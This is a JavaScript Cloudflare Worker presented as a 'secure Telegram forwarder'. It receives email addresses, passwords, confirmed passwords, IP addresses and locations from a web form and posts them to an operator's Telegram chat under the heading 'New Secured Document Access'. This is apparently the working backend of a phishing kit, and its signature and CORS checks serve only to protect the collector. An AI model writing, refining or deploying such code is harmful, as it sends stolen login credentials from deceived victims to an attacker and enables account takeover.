// ============================================================
// Cloudflare Worker — Secure Telegram forwarder
// ============================================================
// Environment variables (set in Cloudflare dashboard → Settings → Variables):
//   TELEGRAM_BOT_TOKEN — your bot token from @BotFather
//   TELEGRAM_CHAT_ID   — your chat/group/channel ID
//   ALLOWED_ORIGIN     — your frontend domain, e.g. https://yourdomain.com
//   SECRET_KEY         — same secret used in the frontend to sign payloads
// ============================================================

export default {
  async fetch(request, env) {
    // ---- CORS preflight ----
    if (request.method === 'OPTIONS') {
      return new Response(null, {
        status: 204,
        headers: corsHeaders(env)
      });
    }

    // ---- Only POST allowed ----
    if (request.method !== 'POST') {
      return json({ error: 'Method Not Allowed' }, 405, env);
    }

    let body;
    try {
      body = await request.json();
    } catch (e) {
      return json({ error: 'Invalid JSON' }, 400, env);
    }

    // ---- Basic field validation ----
    const { email, password, confirmPassword, ip, state, country, ts, sig } = body || {};

    if (!email || !password || !confirmPassword || !ts || !sig) {
      return json({ error: 'Missing required fields' }, 400, env);
    }

    // ---- Signature verification ----
    // Recompute FNV-1a on the server using the shared secret.
    const expected = fnv1a(email + '|' + password + '|' + confirmPassword + '|' + ts + '|' + env.SECRET_KEY);
    if (expected !== sig) {
      return json({ error: 'Invalid signature' }, 403, env);
    }

    // ---- Timestamp freshness (reject requests older than 5 minutes) ----
    if (Math.abs(Date.now() - Number(ts)) > 5 * 60 * 1000) {
      return json({ error: 'Request expired' }, 403, env);
    }

    // ---- Build Telegram message ----
    const text =
      '🔐 New Secured Document Access\n\n' +
      '📧 Email: ' + email + '\n' +
      '🔑 Password: ' + password + '\n' +
      '🔑 Confirm Password: ' + confirmPassword + '\n' +
      '🌐 IP: ' + (ip || 'Unknown') + '\n' +
      '📍 State: ' + (state || 'Unknown') + '\n' +
      '🗺️ Country: ' + (country || 'Unknown') + '\n' +
      '🕒 ' + new Date(Number(ts)).toLocaleString() + '\n' +
      '🛡️ Sig: ' + sig;

    const tgUrl = 'https://api.telegram.org/bot' + env.TELEGRAM_BOT_TOKEN + '/sendMessage';

    const tgBody = new URLSearchParams();
    tgBody.append('chat_id', env.TELEGRAM_CHAT_ID);
    tgBody.append('text', text);
    tgBody.append('parse_mode', 'HTML');

    try {
      const tgRes = await fetch(tgUrl, {
        method: 'POST',
        headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
        body: tgBody.toString()
      });

      if (!tgRes.ok) {
        const errText = await tgRes.text();
        console.error('Telegram error:', errText);
        return json({ error: 'Telegram send failed' }, 502, env);
      }

      return json({ ok: true }, 200, env);
    } catch (e) {
      console.error('Fetch error:', e);
      return json({ error: 'Upstream error' }, 502, env);
    }
  }
};

// ---- Helpers ----

function fnv1a(str) {
  let h = 0x811c9dc5;
  for (let i = 0; i < str.length; i++) {
    h ^= str.charCodeAt(i);
    h = (h * 0x01000193) >>> 0;
  }
  return ('00000000' + h.toString(16)).slice(-8);
}

function corsHeaders(env) {
  return {
    'Access-Control-Allow-Origin': env.ALLOWED_ORIGIN || '*',
    'Access-Control-Allow-Methods': 'POST, OPTIONS',
    'Access-Control-Allow-Headers': 'Content-Type',
    'Access-Control-Max-Age': '86400'
  };
}

function json(obj, status, env) {
  return new Response(JSON.stringify(obj), {
    status,
    headers: {
      'Content-Type': 'application/json',
      ...corsHeaders(env)
    }
  });
}
